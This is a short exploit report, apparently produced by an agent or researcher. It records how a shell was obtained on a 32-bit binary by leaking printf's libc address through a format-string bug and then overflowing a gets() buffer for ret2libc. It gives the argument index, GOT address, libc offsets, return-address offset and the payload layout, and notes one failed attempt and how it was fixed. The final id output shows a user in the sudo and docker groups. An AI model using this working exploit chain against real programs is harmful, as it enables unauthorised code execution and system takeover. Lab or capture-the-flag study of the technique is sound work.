started_at: 1796177031.447580510
shell_at: 1796177104.538760093

# Result
Confirmed shell via format-string leak + gets() ret2libc.

## Final values (justified then verified)
- Format arg index 7: buffer is at [ebp-0x6c]; first printf vararg slot is at
  [ebp-0x84], so buffer bytes land at arg 7. Verified by printing 20 `%p`:
  `AAAA` showed as 0x41414141 at position 7.
- printf@GOT = 0x0804c004: the R_386_JUMP_SLOT relocation for printf in
  `.rel.plt` (readelf -r). printf is already resolved by the "Leak> " call,
  so this slot holds the runtime libc address.
- printf libc offset 0x5c440, system 0x53d20, "/bin/sh" 0x1cb167: from
  /usr/lib32/libc.so.6 (glibc 2.43, Ubuntu) via readelf -s / strings -t x.
- Return-address offset 112 = 108-byte buffer ([ebp-0x6c]) + 4-byte saved ebp,
  from `lea eax,[ebp-0x6c]` / `gets` in vuln().

Payload: p32(printf@GOT) + "%7$s"  -> leak printf
         "A"*112 + p32(system) + p32(0xdeadbeef) + p32("/bin/sh")

## Failed attempts before success: 1
- Attempt 1 failed (no shell; bogus system address 0x080438e4). Cause: the
  leak parser read the 4 literal pointer bytes printed before the leaked
  address. Single numeric value changed: leak-extraction offset 6 -> 10
  (i.e. skip "Leak> " + 4 literal bytes).
- Attempt 2 succeeded.

## Final id output
uid=1000(r1muru) gid=1000(r1muru) groups=1000(r1muru),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),106(docker)
